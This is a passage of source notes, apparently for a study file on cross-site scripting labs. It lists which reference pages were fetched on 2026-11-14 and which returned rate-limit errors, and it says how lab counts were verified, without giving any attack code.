  followed here. The JavaScript-URL lab (test case 27) is confirmed Expert
  by two independent sources.
- Pages fetched directly (2026-11-14): XSS main topic page; XSS cheat sheet
  (2026 edition, all 2,696 lines read); CSP page; client-side template
  injection (AngularJS) page; DOM-clobbering lab page.
- Gaps (recorded, not invented): the following official pages returned HTTP
  429 (upstream rate limit) and were NOT fetched directly — XSS contexts
  page, reflected XSS page, DOM-based main page. Their substance is covered
  here from official-page search snippets plus the fetched pages above; the
  DOM source/sink catalogue is detailed in dom-based-vulnerabilities.md.
  The all-labs page's lab lists did not render (JS-driven); counts were
  verified against the official all-topics listing instead. No newer labs
  beyond the 30 listed surfaced in searches conducted 2026-11-14.
- The exploiting-XSS, web-message-source, and DOM-clobbering main pages
  were not fetched directly; their lab mechanics are covered from official
  lab pages and search snippets as noted in the sibling file.
